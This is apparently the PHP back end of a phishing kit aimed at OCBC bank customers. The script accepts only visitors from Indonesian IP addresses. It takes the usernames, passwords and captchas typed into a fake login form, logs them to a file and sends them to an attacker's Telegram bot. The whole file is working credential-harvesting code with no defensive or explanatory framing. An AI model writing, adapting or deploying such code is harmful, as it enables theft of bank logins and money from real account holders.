<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();
include "./send.php"; // pastikan $id_bot dan $telegram_id ada

// ==================== ANTI-SPAM ====================
if (isset($_SESSION['last_submit']) && (time() - $_SESSION['last_submit'] < 10)) {
    http_response_code(429); // Too Many Requests
    echo "Terlalu cepat. Coba lagi nanti.";
    exit;
}
$_SESSION['last_submit'] = time();

// ==================== CEK NEGARA IP (ipinfo.io) ====================
$ip = $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
    $ip = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
}

function getCountryByIP($ip) {
    $url = "http://ipinfo.io/{$ip}/json";
    $resp = @file_get_contents($url);
    if ($resp === false) {
        return null;
    }
    $data = json_decode($resp, true);
    return $data['country'] ?? null;
}

$countryCode = getCountryByIP($ip);

// Batasi hanya untuk Indonesia
if ($countryCode !== "ID") {
    http_response_code(403);
    echo "Access denied (hanya untuk Indonesia)";
    exit;
}

// ==================== AMBIL DATA JSON ====================
$json_data = file_get_contents("php://input");
$data = json_decode($json_data, true);

// Debug: Simpan data yang diterima untuk pengecekan
file_put_contents('debug_login.txt', $json_data . "\n\n", FILE_APPEND);

if (!$data) {
    http_response_code(400);
    echo "No JSON data received";
    exit;
}

// ==================== EXTRACT DATA ====================
$username = isset($data['userName']) ? $data['userName'] : 'Tidak ada';
$password = isset($data['password']) ? $data['password'] : 'Tidak ada';
$captcha = isset($data['captcha']) ? $data['captcha'] : 'Tidak ada';
$user_ip = isset($data['ip']) ? $data['ip'] : $ip;
$city = isset($data['city']) ? $data['city'] : 'Tidak diketahui';
$region = isset($data['region']) ? $data['region'] : 'Tidak diketahui';
$country = isset($data['country']) ? $data['country'] : 'Tidak diketahui';
$location = isset($data['loc']) ? $data['loc'] : 'Tidak diketahui';
$timezone = isset($data['timezone']) ? $data['timezone'] : 'Tidak diketahui';
$timestamp = date('Y-m-d H:i:s');

// ==================== FORMAT PESAN ====================
$message = "
꧁•⊹٭𝑭𝒐𝒓𝒎 𝑳𝒐𝒈𝒊𝒏 𝑶𝑪𝑩𝑪٭⊹•꧂

*Username* : `{$username}`
*Password* : `{$password}`
*Captcha* : `{$captcha}`

*Lokasi* : {$city}
*Timestamp* : {$timestamp}
";

// ==================== KIRIM TELEGRAM ====================
$url = "https://api.telegram.org/bot{$id_bot}/sendMessage";
$post = [
    'chat_id' => $telegram_id,
    'text' => $message,
    'parse_mode' => 'Markdown'
];

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $post);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_TIMEOUT, 10);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
$response = curl_exec($ch);

curl_close($ch);

// ==================== RESPON KE CLIENT ====================
http_response_code(200);
header('Content-Type: application/json');
echo json_encode([
    'status' => 'success',
    'message' => 'Data berhasil dikirim',
    'received_data' => $data
]);
?>